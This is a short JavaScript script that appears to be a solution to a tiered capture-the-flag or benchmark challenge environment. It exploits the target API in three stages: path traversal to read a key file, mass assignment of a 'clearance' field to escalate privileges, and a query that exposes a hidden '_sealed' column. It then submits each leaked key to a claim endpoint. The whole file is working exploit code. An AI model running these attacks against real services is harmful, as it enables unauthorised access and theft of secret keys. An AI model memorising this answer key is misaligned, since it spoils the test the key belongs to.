const base = String(process.env.MAKEFUN_ENV_URL || "").replace(/\/+$/, "");

async function req(method, target, body) {
  const options = { method: method, headers: {} };
  if (body !== undefined) {
    options.headers["content-type"] = "application/json";
    options.body = JSON.stringify(body);
  }
  const response = await fetch(base + target, options);
  return response.json();
}

function pick(value) {
  return String(value === undefined || value === null ? "" : value).trim();
}

async function main() {
  // Tier 1: path traversal in the file route.
  const leaked = await req("GET", "/v1/files?name=public/../keys/tier-01.wif");
  await req("POST", "/v1/claim", { tier: 1, key: pick(leaked.text) });

  // Tier 2: mass assignment of "clearance" on the account route.
  await req("POST", "/v1/account", { display_name: "a", clearance: "custodian" });
  const sealed = await req("GET", "/v1/custody/sealed");
  await req("POST", "/v1/claim", { tier: 2, key: pick(sealed.sealed.wif) });

  // Tier 3: hidden _sealed column reachable through the query route.
  const result = await req("POST", "/v1/query", {
    q: 'find accounts where plan="custody" show plan,_sealed'
  });
  const row = result.rows.find((r) => r && r._sealed);
  await req("POST", "/v1/claim", { tier: 3, key: pick(row && row._sealed) });
}

main().catch((error) => {
  console.error(error && error.message ? error.message : error);
  process.exit(1);
});
